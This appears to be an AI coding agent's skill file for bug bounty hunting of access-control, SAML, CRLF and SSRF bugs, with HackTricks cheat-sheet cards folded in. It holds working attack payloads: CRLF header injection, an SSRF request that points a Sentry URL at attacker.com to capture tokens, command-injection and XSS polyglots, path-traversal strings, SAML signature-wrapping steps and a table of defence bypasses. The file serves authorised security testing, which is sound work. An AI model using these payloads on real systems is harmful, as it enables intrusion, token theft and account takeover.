---
name: misc
description: Hunting skill for misc vulnerabilities. Built from 225 public bug bounty reports. Use when hunting misc on any target.
---

# misc — consolidated hunting skill

> **Consolidated skill.** Collected into one place from: `hunt-misc`.
> Original `hunt-*`/`*-hunter-agent` skills moved to `~/.claude/skills/.trash/`; the `bug-bounty`/`bb-local-toolkit`/`sec-88` mega-skills were mined but left intact.

# ═══ Part 1 — Deep hunting skill (from misc) ═══

## Crown Jewel Targets

**Why this vuln class pays:**
MISC vulnerabilities span access control failures, information disclosure, session/auth logic bugs, and misconfiguration — the categories that consistently produce the highest payouts because they map directly to business impact: data exposure, account takeover, privilege escalation, and infrastructure compromise.

**Highest-value targets:**
- **SaaS platforms with role hierarchies** (Shopify, GitHub, GitLab) — any boundary between owner/admin/staff/guest is a privilege escalation surface
- **Identity/auth flows** — invitation links, password reset, SAML SSO, OAuth token scopes
- **Multi-tenant systems** — one tenant touching another tenant's data
- **Internal APIs** — LFS endpoints, pre-receive hooks, internal GraphQL/REST that assume caller is trusted
- **Domain/DNS management features** — transfer controls, subdomain delegation
- **Token/credential management** — PAT scopes, deploy keys, API tokens stored in config fields

**Asset types that pay most:**
- Core product APIs (not marketing subdomains)
- Enterprise/self-hosted editions (GitHub Enterprise, GitLab EE)
- Partner/collaborator invitation systems
- OAuth app integrations and webhook endpoints

---

## Attack Surface Signals

**URL patterns to watch:**
```
/admin/*/transfer
/invitations/*
/partners/*/accept
/api/v*/repos/*/lfs/*
/-/settings/integrations/sentry
/api/v*/user/installations
/hooks/pre-receive/*
/reset-password?token=
/auth/saml/callback
/api/v*/packages/pypi/*
```

**Response header signals:**
```
X-Request-Id (pitchfork/Rack — check for header injection)
X-Shopify-Shop-Api-Call-Limit
X-GitLab-*
```

**JS patterns revealing internal surfaces:**
```javascript
// Look for hardcoded internal API paths
fetch('/internal/api/
graphql { installations(
"scope": [], // empty scopes on tokens
"permissions": {"contents": "read"} // minimal scope PATs
```

**Tech stack signals:**
- Ruby/Rack middleware (CRLF injection risk in `pitchfork`)
- SAML SSO enabled on enterprise instances
- PyPI proxy/mirror configurations (dependency confusion)
- Sentry error tracking integration fields (SSRF/token leak vector)
- Multi-role invitation systems (partners, staff, collaborators)

---

## Step-by-Step Hunting Methodology

1. **Map all role/permission boundaries** — enumerate every role level (owner → admin → staff → guest → removed) and document what each role *should* see

   **Marker Discipline:** when probing role boundaries by injecting unique tokens / identifiers into per-role test data, markers MUST be unique random alphanumeric strings (8+ chars, no English words, no protocol keywords). Bad markers: `test`, `marker`, `attacker`, `evil`, `admin`, `AAAA`. Good markers: `cpmark987abc`, `x4hd2k9pq`. Before claiming any reflection, search the baseline (no-marker) response for the marker — if it appears naturally, change your marker.

   **Body-Diff Rule:** a privilege-bypass claim requires response BODY differential, not status-code-only. 200 OK with byte-identical body to baseline is NOT a bypass. Always diff bodies side-by-side before claiming bypass. Status-code-only claims are the most common rejected-as-N/A category on bug-bounty platforms.

2. **Test invitation flows end-to-end** — accept invitations without completing verification steps; modify invitation tokens; test whether accepting an invitation as a different user grants access

3. **Test post-removal access** — add a user to a resource, remove them, then test if their session/token still grants access (especially after company/org removal)

4. **Fuzz token scope enforcement** — create PATs/tokens with minimal or no scopes, then call API endpoints that *should* require elevated scopes

5. **Test cross-tenant resource access** — as Tenant A, attempt to read/write Tenant B's resources by manipulating IDs, paths, or headers

6. **Probe internal/undocumented API endpoints** — look for LFS endpoints, internal GraphQL operations, pre-receive hook environments, webhook delivery logs

7. **Check SAML/SSO logic** — test signature verification bypass by stripping signatures, modifying NameID, replaying assertions, or manipulating XML namespace

8. **Audit configuration fields for SSRF/token exfiltration** — any URL field in admin settings (Sentry DSN, webhook URL, proxy URL) is a potential SSRF or credential leak

9. **Test password reset and email verification flows** — skip email verification steps; test whether reset tokens are scoped to a single user; test token reuse

10. **Check HTTP header injection points** — any user-controlled input passed into response headers via Ruby/Rack middleware; test CRLF sequences

11. **Verify DNS/subdomain hygiene** — enumerate subdomains, check for dangling CNAME records, verify SPF/DMARC/DKIM records

12. **Test package registry proxy configurations** — look for dependency confusion via forwarded requests to public registries (PyPI, npm, RubyGems)

---

## Payload & Detection Patterns

**CRLF/Header Injection (Ruby Net::HTTP, Rack/pitchfork):**
```bash
# Test CRLF in header values
curl -v "https://target.com/path" \
  -H $'X-Custom: value\r\nInjected-Header: evil'

# URL-encoded variant
curl -v "https://target.com/redirect?url=https://evil.com%0d%0aSet-Cookie:%20session=attacker"

# Test in pitchfork/Rack apps — inject via query param reflected in Location header
curl -v "https://shop.myshopify.com/login?return_to=%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(1)</script>"
```

**Privilege escalation via invitation bypass:**
```bash
# Accept invitation without email verification
curl -X POST "https://target.com/invitations/INVITE_TOKEN/accept" \
  -H "Cookie: session=UNVERIFIED_SESSION" \
  -d '{"role":"admin"}'

# Test invitation token for another user
curl -X GET "https://target.com/partners/PARTNER_ID/invitation/accept?token=LEAKED_TOKEN" \
  -H "Cookie: session=VICTIM_SESSION"
```

**Token scope bypass (GitHub/GitLab PAT):**
```bash
# Call privileged endpoint with minimal-scope token
curl -H "Authorization: token ghp_MINIMAL_SCOPE_TOKEN" \
  "https://api.github.com/repos/org/private-repo/issues"

# Test suspended installation access
curl -H "Authorization: Bearer USER_TO_SERVER_TOKEN" \
  "https://api.github.com/app/installations/SUSPENDED_INSTALL_ID"
```

**SSRF via config URL fields (Sentry integration):**
```bash
# Change Sentry URL to internal listener
curl -X PUT "https://gitlab.com/api/v4/projects/PROJECT_ID/services/sentry" \
  -H "PRIVATE-TOKEN: MAINTAINER_TOKEN" \
  -d '{"api_url": "https://attacker.com/capture", "auth_token": "sentry_token"}'
```

**ReDoS detection:**
```bash
# Test Ruby URI parser
ruby -e 'require "uri"; URI.parse("http://a.com?" + "a"*5000 + "##")'

# Test IPAddr
ruby -e 'require "ipaddr"; IPAddr.new("0." * 1000 + "0")'

# Timing-based detection
time curl "https://target.com/search?q=aaaa" # baseline
time curl "https://target.com/search?q=$(python3 -c 'print("a"*5000 + "##")')"
```

**Grep patterns for source recon:**
```bash
# Find SAML signature verification
grep -r "validate_signature\|verify_signature\|skip.*signature" --include="*.rb"

# Find hardcoded or weak scope checks
grep -r "without_scope\|any_scope\|scope.*bypass" --include="*.rb"

# Find invitation acceptance without verification
grep -r "accept.*invitation\|invitation.*accept" --include="*.rb" | grep -v "verified\|confirmed"

# Find internal API routes
grep -r "internal_api\|/_internal/\|/internal/" --include="*.rb" --include="*.js"
```

**Dangling subdomain / DNS check:**
```bash
# Check for obsolete DNS records
dig CNAME handbook.gitlab.com
curl -sI https://handbook.gitlab.com | head -5
# Look for NXDOMAIN or 404 on hosting provider = takeover candidate

# SPF check
dig TXT rubylang.org | grep spf
# Missing or ~all = email spoofing risk
```

---

## Common Root Causes

1. **Soft deletes without permission invalidation** — removing a user from an org marks them as removed but doesn't revoke active sessions or cached permission checks; subsequent API calls still pass old auth context

2. **Invitation acceptance without verification gate** — developers implement invitation flow optimistically (assume user who received email is legitimate) and skip re-verification when token is consumed by a different session

3. **Token scope checked at issuance, not at use** — PAT/OAuth scopes validated when token is created but individual API endpoint handlers don't re-check scope, trusting middleware that may have a gap

4. **Role-based access control checked at UI layer only** — frontend hides buttons for restricted roles but backend API endpoints don't enforce the same restriction; direct API calls bypass UI gating

5. **SAML XML parsing quirks** — signature covers only part of the document; XML canonicalization differences allow unsigned content to pass verification; namespace prefix attacks

6. **Config/URL fields trusted as internal** — integration URL fields (Sentry, webhooks) assumed to be set only by trusted admins; maintainer-level roles can modify them to exfiltrate tokens

7. **Ruby header injection via string interpolation** — developer builds HTTP response headers by string concatenation without sanitizing newlines; Rack 3 behavioral changes exposed previously-hidden bugs

8. **Proxy/mirror configs forwarding all requests upstream** — package registries configured to fall back to public registries without restricting which packages are internal-only, enabling dependency confusion

9. **Pre-receive hook environments exposing privileged context** — hook scripts run with access to internal environment variables, git internals, or SSH keys that shouldn't be user-accessible

10. **Multi-device session design conflated with session fixation** — engineers implement "remember me across devices" by issuing non-expiring tokens, treating it as a feature while creating persistent access risk

11. **Server-policy responses mistaken for state-based oracles** — when many different path types return the SAME response shape, suspect a server-side blocklist/policy filter, NOT a real file-existence / user-existence / resource-existence oracle. Engineers add blanket filters (e.g., "block any path ending in `.config`/`.ashx`/`.asmx`/`.svc`") that return the same error regardless of whether the underlying file exists. Don't infer "file exists" from "blocked"; verify with an independent signal (Collaborator callback, response-time differential at scale, or out-of-band confirmation). Lesson: SharePoint's `download.aspx?SourceUrl=` returned `"blocked from this Web site by the server administrators"` for `.ashx`/`.asmx`/`.svc`/`.config` extensions regardless of whether the underlying file existed — looked like a file-existence oracle, was actually the extension blocklist. Treating it as the former produced a list of "discovered custom customer-branded endpoints" that didn't actually exist.

---

## Bypass Techniques

**Defender mitigations and how to bypass them:**

| Defense | Bypass |
|---|---|
| Email verification on invitation | Accept token in a different session before verification step completes; test if token is single-use or multi-use |
| Role check on API endpoint | Find alternative API versions (`/v3/` vs `/v4/`), GraphQL aliases, or internal endpoints that skip middleware |
| SAML signature validation | Strip signature element entirely; use XML namespace confusion; inject additional unsigned `Assertion` elements |
| PAT scope enforcement | Find endpoints that check scope at the collection level but not on individual sub-resources; test legacy API versions |
| Token revocation on user removal | Revoke at the org level but not at the app/installation level; test cross-installation token reuse |
| Input sanitization on header values | Try `%0d%0a`, `\r\n`, `\u000d\u000a`, null bytes followed by CRLF; test middleware version-specific parsing |
| Restricting internal API to localhost | Find SSRF vector (Sentry URL, webhook URL) to make server call the internal endpoint on your behalf |
| ReDoS regex hardening | Try different anchor points — if `#` is patched, try `?`, `%`, or other RFC-special characters that trigger backtracking |
| Dependency pinning | Change package names slightly (typosquatting) or target internal package names that aren't published to public registry |
| Subdomain claim validation | Monitor for hosting provider account deletions; use certificate transparency logs to find unclaimed subdomains |

---

## Gate 0 Validation

Before writing the report, answer these three questions:

1. **What can the attacker DO right now?**
   Must be a concrete action: read customer PII, escalate to admin role, take over an account, transfer a domain asset, exfiltrate an API token, inject a response header. "Could potentially..." is not sufficient.

2. **What does the victim LOSE?**
   Must map to a real asset: customer data, account control, financial assets (domains), credentials, code repository contents, or platform trust. "Security best practices not followed" is not a valid answer.

3. **Can it be reproduced in 10 minutes from scratch?**
   Write out the exact steps (no special tooling, no race conditions that require luck). If you need pre-existing conditions (e.g., must already be a maintainer), state them explicitly and verify they're realistic for an attacker to achieve.

---

## Real Impact Examples

**Scenario A — Privilege Escalation via Unverified Partner Invitation (Shopify-class)**
An attacker receives a partner invitation link for a low-privilege role. Before completing email verification, they use the invitation token in a session authenticated as a different account (or no account). The platform grants the elevated partner role without confirming identity, allowing the attacker to access merchant data, install apps, or modify store configurations for all stores in the partner account. Business impact: full partner-level access to hundreds of merchant stores with no legitimate relationship established.

**Scenario B — Cross-Tenant Data Persistence After Removal (Shopify/GitLab-class)**
A staff member with restricted permissions is removed from a company account after a dispute. Their session token remains valid because revocation only updates the membership table, not the session store. The ex-employee continues to access customer PII, order data, and financial reports via direct API calls for days or weeks post-termination. Business impact: GDPR/CCPA breach exposure, potential extortion leverage, competitive intelligence theft.

**Scenario C — SAML Signature Bypass for Account Takeover (GitHub Enterprise-class)**
An attacker targeting a GitHub Enterprise instance with SAML SSO enabled crafts a SAML response where the `Signature` element is stripped or moved to cover only a non-critical assertion attribute. The XML parser accepts the document as valid; the signature verifier passes because the signed sub-element validates correctly; the NameID (username/email) in the unsigned portion is set to a victim admin account. Attacker authenticates as the victim with no knowledge of their password or MFA. Business impact: full admin access to all private repositories, CI/CD secrets, and GitHub Actions workflows in the enterprise.

---

## Chains & Compositions (Senior Hunting)

A checklist tells you what to look for one bug at a time. Senior work composes primitives into multi-step engagements that reach impact. Each chain below is built from existing primitives in this skill's methodology and root causes — paired with a secondary primitive from a neighbouring skill. The pattern across them all: **the secondary primitive is what produces impact**. A standalone soft-delete IDOR is N/A; pair it with a session-store that doesn't invalidate, and it's High.

### Chain 1 — Soft-Delete + Post-Removal Session Persistence → Cross-Tenant PII

- **A.** Identify a "remove member" endpoint that flips an `active=false` flag or deletes a membership row but does NOT invalidate the user's session or revoke their issued tokens (root cause #1: soft deletes without permission invalidation).
- **B.** Log in as the to-be-removed staff member; capture the session cookie / PAT.
- **C.** Have the org admin remove the user via the normal flow. Wait. Re-issue the same API calls (`GET /admin/orders`, `GET /admin/payouts`, `GET /admin/customers`) using the captured token.
- **Impact:** API calls keep succeeding for days or weeks post-removal — cached permission checks pass the old auth context. GDPR/CCPA breach exposure; potential extortion leverage; competitive intelligence theft.
- **Real shape:** Shopify removed-staff session persistence class (2022); GitLab cached-permissions-after-removal class. Pairs with `ato` Path 5 (session-fixation).

### Chain 2 — Invitation Token Reuse + Skipped Verification → Privileged Role Injection

- **A.** Receive an invitation link for a low-privilege role at the target.
- **B.** Before completing email verification, POST the invitation token from a different session (incognito browser / anonymous request).
- **C.** Server grants the invited role without re-verifying that the consuming session matches the invited email — new identity inherits the invitation's scope.
- **Impact:** Privilege-escalated foothold without owning the invited email address. For partner-portal invitations (where a partner-tier role manages hundreds of downstream merchants), this is the Shopify Partners-class Critical.
- **Real shape:** Multiple H1 Shopify Partners disclosures 2020-2022 (root cause #2). Pairs with `auth-bypass` step 7 (invitation flow verification).

### Chain 3 — CRLF in Ruby Header + Cache Poisoning → Mass Stored XSS at CDN Scale

- **A.** Identify CRLF injection in a Ruby `Net::HTTP` / Rack response header — user-controlled value flows into `Location:` or a custom `X-*` header (root cause #7: Ruby header injection via string interpolation).
- **B.** Inject `%0d%0aSet-Cookie: session=attacker` or a duplicate `Cache-Control: public, max-age=3600` that pollutes the cache-key normalisation across CDN tiers.
- **C.** Cache stores the poisoned response for the full max-age. Every CDN-edge visitor in the affected geo receives the attacker's `Set-Cookie` or attacker-controlled body.
- **Impact:** Cross-customer XSS / session fixation at full CDN scale; persistent until cache TTL expires; affects every visitor to that path.
- **Real shape:** GitLab CRLF + cache poisoning chain (H1 #1160407 / Iustin Ladunca, 2021); Rack 3 behavioural-change ecosystem advisories (2022-2023). Pairs with `cache-poison` citation #7 and #10 (Akamai hop-by-hop class).

### Chain 4 — SAML XSW + Parser Differential → Admin Claim Injection → SSO ATO

- **A.** Capture a valid SAMLResponse via the legitimate auth flow (Burp filter for `SAMLResponse=` POST bodies on `/saml/acs` or `/Shibboleth.sso`).
- **B.** Inject a sibling `<Assertion>` element so the signature-checker XML parser (REXML/Xerces) resolves a different node than the business-logic XML parser (Nokogiri/JAXP). Sign the outer benign assertion; embed `<NameID>admin@victim</NameID>` in the unsigned inner assertion.
- **C.** SP signature validates against the outer element; SP business logic reads the inner one; admin role assumed without password or MFA.
- **Impact:** Full enterprise SSO compromise. Every SAML-gated app inherits the spoofed admin identity for the session lifetime.
- **Real shape:** GitHub Enterprise CVE-2025-25291 / CVE-2025-25292 (parser differential, 2025); samlify CVE-2025-47949. Cross-refs `auth-bypass` Disclosed Report Citation #5 and #7, and root cause #5 (SAML XML parsing quirks).

### Chain 5 — Token-Scope Check at Issuance, Not at Use → Cross-Tenant Write via Low-Scope PAT

- **A.** Create a personal access token / OAuth token with `read:user` scope only. Confirm via `GET /api/me/tokens`.
- **B.** Call a write endpoint that should require `write:*` (e.g. `DELETE /repos/{org}/{repo}/issues/{n}`). Server checks "is authenticated" via middleware but the individual handler doesn't re-verify the PAT's scope subset.
- **C.** Write action succeeds despite the token being read-only.
- **Impact:** PAT scope model is functionally broken — every read-only token is write-equivalent on the affected endpoints. Mass-exploitable across the userbase by anyone with a leaked PAT.
- **Real shape:** GitHub PAT scope-at-issuance-not-at-use class (root cause #3). Pairs with step 4 (PAT scope enforcement fuzzing) and `api-misconfig` JWT scope bypasses.

### Chain 6 — Subdomain Takeover at OAuth `redirect_uri` Allowlist → Auth-Code Theft → ATO

- **A.** Enumerate OAuth `redirect_uri` allowlist via the `/oauth/authorize` flow; note any wildcard `*.target.com` or takeover-candidate hostname in the static list.
- **B.** Find a takeover-able subdomain (`legacy.target.com` CNAME'd to deleted Vercel project / Heroku app / S3 bucket — `subdomain` step 1).
- **C.** Claim the subdomain. Host an OAuth callback receiver. Send victim to `/oauth/authorize?redirect_uri=https://legacy.target.com/cb&response_type=code&...`. Auth code lands on attacker host. Exchange via token endpoint. ATO.
- **Impact:** Persistent 1-click ATO every time the OAuth flow runs against the affected client.
- **Real shape:** Microsoft Azure DevOps `cloudapp.azure.com` + wildcard `*.visualstudio.com` reply_to chain (Binary Security, Nov 2022). Cross-refs `subdomain` Disclosed Report Citation #12.

### Operator-level pattern

When you confirm a misc primitive at A, **immediately** ask: what state-machine, cache layer, sibling endpoint, or auth-state-skew can amplify it? The first primitive is the entry pass. The chain is the deliverable. Every Workstream-A skill citation in this bundle pairs with at least one chain shape above:
- `auth-bypass` — Chains 2, 4, 5
- `cache-poison` — Chain 3
- `saml` — Chain 4
- `subdomain` — Chain 6
- `ato` — Chains 1, 2, 5, 6 (all terminal-impact paths)

---

## Related Skills & Chains

- **`saml`** — SAML signature wrapping (XSW1–XSW8) is the canonical "misc auth" critical. Chain primitive: SAML XSW + `saml` AttributeStatement injection → NameID swap → ATO of victim admin via SSO with no password.
- **`business-logic`** — Misc role/permission desync bugs overlap with business-logic state-machine flaws. Chain primitive: business logic (invitation-before-verify) + role assignment without identity confirmation → tenant takeover.
- **`auth-bypass`** — Session-revocation gaps and stale-token issues are pure auth-bypass primitives. Chain primitive: removed user retains session token → `auth-bypass` → post-termination data exfil and persistent access.
- **`ato`** — Most misc auth bugs end at account takeover. Chain primitive: signature-stripping / NameID injection + `ato` Path 6 (JWT/SAML manipulation) → admin ATO across enterprise.
- **`security-arsenal`** — Load the SAML Raider payload pack, the session-revocation probe checklist, and the Always-Rejected list (rate-limiting on auth, theoretical issues, user enumeration without sensitive PII).
- **`triage-validation`** — Apply the 7-Question Gate plus the Body-Diff Rule: misc bugs are the highest-N/A category — a state desync claim needs a concrete cross-tenant read or admin-action PoC, not just "the API let me call it".

---

## Related sec-88 references (left in place, not dismantled)

- `~/.claude/skills/sec-88/references/misc.md`


# ═══ Technique cards (folded from methodology/cards/vuln) ═══

**Technique cards — navigation**

These folded HackTricks cards extend the misc skill with generic, cross-class *reflection triage, data-exfiltration routing, and whole-surface checklists* — use them to fan out from a single observable (a reflected value, a session-rendered secret, an unmapped surface) into the right dedicated class. (Note: 4 cards are actually present below — the fold also brought in `sensitive-information-exfiltration.md`; no `integer-overflow.md` card exists in this file.)

**Grouped index**

*Reflection payload sheets — fire at any reflected input*
- ▸ **Reflecting Techniques — PoCs & Polyglots Cheatsheet** — one master polyglot + per-class basic probes to triage which injection class fires.
- ▸ **Web Vulns Shotgun Payloads & Differential Probes** — broader shotgun block plus parser/body-differential, Unicode-normalization, and blind-SSTI oracle probes.

*Whole-surface routing*
- ▸ **Web Vulnerabilities Methodology (master checklist)** — maps every web surface (proxy, input, headers, auth, formats, files, identity, framework, CMS, API) to its class and page.

*Sensitive-data theft*
- ▸ **Stealing Sensitive Information from a Web Page** — index of exfil primitives (CORS bypass, XSS, XS-Leaks, dangling markup, clickjacking) for session-rendered data.

**Overlap & dedup (nothing deleted)**
- The two reflection sheets substantially overlap. Treat **Web Vulns Shotgun** as *primary* (strictly broader — adds parser/body-differential, Unicode, blind-oracle probes); **PoCs & Polyglots** is the fast-triage *supplement*.
- Their CRLF/ReDoS payloads overlap the original **Payload & Detection Patterns** section — but the original is misc-specific (Ruby/Rack CRLF, PAT scope, SAML). Keep the original *primary* for misc auth/access-control; the cards are *supplementary* generic triage.
- **Web Vulnerabilities Methodology** is strictly broader than the skill's own "Step-by-Step Hunting Methodology": when the target surface exceeds misc auth/infoleak, route from this card.

## Cards

<!-- card:pocs-and-polygloths-cheatsheet.md -->
### ▸ Reflecting Techniques — PoCs & Polyglots Cheatsheet
*source: `methodology/cards/vuln/pocs-and-polygloths-cheatsheet.md`*

# Reflecting Techniques — PoCs & Polyglots Cheatsheet

`pentesting-web/pocs-and-polygloths-cheatsheet/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/pocs-and-polygloths-cheatsheet/README.md)

> A fast reflection-testing cheatsheet: polyglot strings and per-class basic probes to fire at any point where user input is reflected into a response, to triage which injection class fires.

## Fire when you see (fingerprints)
- any parameter/header value reflected verbatim into HTML, headers, JS, templates or redirects
- reflected input in a Location/redirect header (CRLF, open-redirect)
- reflected input echoed in page title/body (dangling markup, XSS)
- file-path-shaped parameters (?file=, ?page=, ?template=)
- math marker 49 appearing where {{7*7}}/${7*7}/<%=7*7%> was submitted (CSTI/SSTI)
- time delay on sleep-based polyglot (command injection)


## Detection
- Submit the single master polyglot (line covering SSTI/CMDi/CRLF/XSS/LFI/redirect) and observe which class fires
- CSTI/SSTI: submit {{7*7}} [7*7] ${7*7} <%= 7*7 %> ${{7*7}} #{7*7} and look for 49 in output
- Command injection: ;ls ||ls; `ls` $(ls) %0Als, and sleep-based polyglots to time blind
- CRLF: inject %0d%0a-prefixed header payloads and check for split headers / injected Location
- File inclusion/traversal: /etc/passwd, ../../../../etc/hosts, Windows hosts path, UNC \\collab/mal.php
- Open redirect/SSRF: www.whitelisted.com.evil.com, //google.com, javascript:alert(1)
- ReDoS: catastrophic-backtracking strings to detect regex DoS
- SSI/ESI: inject <!--#echo--> / <esi:include> directives
- XSS: context-breaking polyglots that escape tag/attribute/script/comment contexts


## Exploitation
- Pick the class that reflected, then pivot to that class's dedicated page for context-specific payloads
- Use the all-in-one polyglot to cover many classes in a single request where request budget is limited
- Context-breakout XSS polyglots close </noscript></title></textarea></style></template></noembed></script> then inject <svg onload>/onmouseover


## Payloads
```
{{7*7}}${7*7}<%= 7*7 %>${{7*7}}#{7*7}${{<%[%'"}}%\
1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS}
/*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/
%0d%0aLocation:%20http://attacker.com
%3f%0d%0aLocation:%0d%0aContent-Type:text/html%0d%0aX-XSS-Protection%3a0%0d%0a%0d%0a%3Cscript%3Ealert(document.domain)%3C/script%3E
javascript:"/*'/*`/*--></noscript></title></textarea></style></template></noembed></script><html \" onmouseover=/*<svg/*/onload=alert()//>
-->'"/></sCript><deTailS open x=">" ontoggle=(confirm)``>
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0D%0A//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
';alert(String.fromCharCode(88,83,83))//...</SCRIPT>
../../../../../../etc/hosts  ·  C:/windows/system32/drivers/etc/hosts  ·  \\collab.burpcollab.com/mal.php
www.whitelisted.com.evil.com  ·  //google.com  ·  javascript:alert(1)
(\w*)+$  ·  ([a-zA-Z]+)*$  ·  ((a+)+)+$   (ReDoS)
```


## Notes
- Explicitly NOT a comprehensive test suite — a triage/fast-summary aid; follow the linked class page for real validation
- Intentionally omits Content-Type-dependent injections (XXE, DB-specific SQLi/NoSQLi) because they depend on request format/backend
- Sources: PayloadsAllTheThings, PortSwigger Web Security Academy, OWASP WSTG


## Related
- client-side-template-injection-csti.md
- command-injection.md
- crlf-0d-0a.md
- file-inclusion/
- open-redirect.md
- ssrf-server-side-request-forgery/
- regular-expression-denial-of-service-redos.md
- server-side-inclusion-edge-side-inclusion-injection.md
- ssti-server-side-template-injection/
- xslt-server-side-injection
- xss-cross-site-scripting/

---

<!-- card:sensitive-information-exfiltration.md -->
### ▸ Stealing Sensitive Information from a Web Page
*source: `methodology/cards/vuln/sensitive-information-exfiltration.md`*

# Stealing Sensitive Information from a Web Page

`pentesting-web/sensitive-information-exfiltration.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sensitive-information-exfiltration.md)

> Index of techniques for exfiltrating session-rendered sensitive data (cookies, account data, card details) from a web page, spanning CORS bypass, XSS, XS-Leaks, dangling markup, same-site leaks, and clickjacking.

## Fire when you see (fingerprints)
- A page renders session-dependent sensitive data (cookies, account info, credit-card / PII) based on the current authenticated session
- CORS misconfiguration allowing a malicious origin to read authenticated responses (reflected Access-Control-Allow-Origin with credentials)
- Reflected or stored input rendered without encoding (XSS primitive) in the sensitive origin
- HTML injection without script execution (dangling markup / scriptless injection surface)
- Attacker can influence a cross-origin response prefix (content-sniffing XS-Leak)
- Sensitive page lacks framing protections (no X-Frame-Options / CSP frame-ancestors) -> clickjacking


## Detection
- Probe CORS: send cross-origin request with a malicious Origin and credentials, check whether sensitive response is readable
- Confirm XSS execution primitive in the target origin that can read and exfiltrate the displayed data
- Test XS-Leaks via content sniffing where response prefix is attacker-influenceable (UTF-16 script parsing, .ico image-width leaks)
- Test dangling-markup / scriptless HTML injection to capture page content when script injection is blocked
- Test same-site HTML injection to probe a different page via browser side channels (SS-Leaks)
- Check framing protection headers and build a clickjacking PoC overlay on the sensitive page


## Exploitation
- CORS bypass: malicious origin reads cross-origin authenticated responses
- XSS: injected JS reads and exfiltrates the sensitive information (see multi-channel XSS information-exfiltration payload)
- XS-Leaks via content sniffing: browser script/image parsing exposes cross-origin content without XSS in the target origin
- Dangling markup: injected HTML elements capture sensitive content when scripting is unavailable
- Same-site leaks: same-origin HTML injection probes a different page through side channels
- Clickjacking: trick the user into interacting with the sensitive page when framing protections are absent


## Escalation
- Exfiltration of session cookies -> session hijack / account takeover
- Exfiltration of account data or credit-card/PII -> fraud, full data disclosure


## Bypasses
- XS-Leaks and dangling-markup serve as scriptless fallbacks when XSS in the target origin is unavailable
- Content-sniffing XS-Leaks work cross-origin without any XSS in the target origin


## Notes
- This is a routing/index page: each technique has its own dedicated page linked below
- Choose technique by what primitive is available: XSS present -> direct read; no script -> dangling markup / XS-Leaks / SS-Leaks; readable cross-origin -> CORS bypass; interaction-based -> clickjacking


## Related
- cors-bypass
- xss-cross-site-scripting
- xss-cross-site-scripting/xss-information-exfiltration-payload
- xs-search (content-sniffing leaks: UTF-16 scripts, .ico image widths)
- dangling-markup-html-scriptless-injection
- dangling-markup same-site-leaks (SS-Leaks)
- clickjacking

---

<!-- card:web-vulnerabilities-methodology.md -->
### ▸ Web Vulnerabilities Methodology (master checklist)
*source: `methodology/cards/vuln/web-vulnerabilities-methodology.md`*

# Web Vulnerabilities Methodology (master checklist)

`pentesting-web/web-vulnerabilities-methodology.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/web-vulnerabilities-methodology.md)

> A routing checklist that maps every observable web attack surface — proxies, user input, forms/WebSockets, headers, auth bypasses, structured formats, files, identity, servers, frameworks, CMS, APIs and supply chain — to the specific vulnerability class and HackTricks page to test.

## Fire when you see (fingerprints)
- Intermediary proxies / CDN in front of origin (Cloudflare, Akamai, Fastly, Varnish) → smuggling, cache poison/deception, hop-by-hop, ESI
- Any user input reflected in response → reflected-value injection family
- Search fields hitting a backend datastore → injection family (SQL/NoSQL/LDAP/XPath/ORM/RSQL/ReDoS)
- WebSockets, auto-submitting forms, postMessage handlers present
- HTTP headers like X-Forwarded-Host, CSP, CORS, Set-Cookie, WWW-Authenticate; Referer/Referrer-Policy
- Exposed /install/ /setup/ /init/ /admin/install /setup/setupadministrator.action or readable /config/database.php
- Structured-data endpoints: serialized objects, JWT (3 base64url segments), XML/JSON/YAML, GraphQL, gRPC-Web, SOAP
- File upload / file-generation (PDF, reports) features
- OAuth/SAML/Passkey(WebAuthn) flows; QR/device-code cross-device login
- Server/middleware banners: Apache, Nginx, IIS, Tomcat, Spring Actuators, Werkzeug/WSGI, PUT/WebDAV
- Framework artifacts in bundles/*.map: Next-Action, createServerReference, queryHash/persistedQuery, grpc-web, tRPC router names, feature flags, role strings
- CMS/SaaS fingerprints: WordPress, Joomla, Drupal, Moodle, Prestashop, Jira, Grafana, Rocket.Chat, Zabbix, SharePoint, Sitecore
- Firebase/S3/GCS buckets, Imagemagick, Artifactory; loopback JSON-RPC agent on a local port


## Detection
- Walk the checklist section by section against the target's observed surface; confirm each major vuln class and component has been reviewed
- Download front-end bundles and *.map before assuming a route/action is unreachable — grep for leaked server actions, persisted-query hashes, admin routes, role strings
- Fuzz for installer/reconfig leftovers: ffuf/dirsearch with install, setup, wizard, init, upgrade, db, config, admin wordlists
- For reflected values, run the pocs-and-polygloths polyglots to quickly test several classes at once
- For localhost WebSocket IPC: observe emitted frames to clone type/name/args, scan launcher port range, confirm by protocol banner (mind Chrome 147 LNA prompt)
- For passkeys: treat QR/device-code/wallet approvals like reset tokens — test replay, stale approvals, session swapping, cross-device ceremony binding


## Exploitation
- Proxy layer: hop-by-hop header abuse, cache poisoning/deception, HTTP request/response smuggling & desync, H2C smuggling, ESI/SSI injection, XSLT SSI, Cloudflare uncovering, WAF bypass
- Reflected input: CSTI, command injection, CRLF, dangling markup, LFI/path traversal, open redirect, prototype-pollution→XSS, SSRF, SSTI, reverse tab-nabbing, XSS, service-worker abuse, WASM pivots, XSSI, XS-Search
- Search/datastore: SQLi, NoSQLi, LDAP, XPath, ORM, RSQL injection, ReDoS
- Forms/WS/postMessage: CSRF, cross-site WebSocket hijacking (+localhost IPC create→privileged-action chaining, JVM-flag OnOutOfMemoryError RCE), phone-number/OTP normalization, postMessage vulns
- Installer abuse: point wizard at attacker-controlled DB → admin creation / state disclosure / DoS; check session survival after DB restore
- Structured objects: deserialization, email header injection, JWT attacks, JSON/XML/YAML hacking, XXE, GraphQL, gRPC-Web, SOAP/JAX-WS ThreadLocal auth bypass, inbound webhook forgery
- Files: file upload, formula/CSV injection, PDF injection, server-side XSS
- Identity: OAuth→ATO, SAML attacks, passkey/WebAuthn workflow confusion
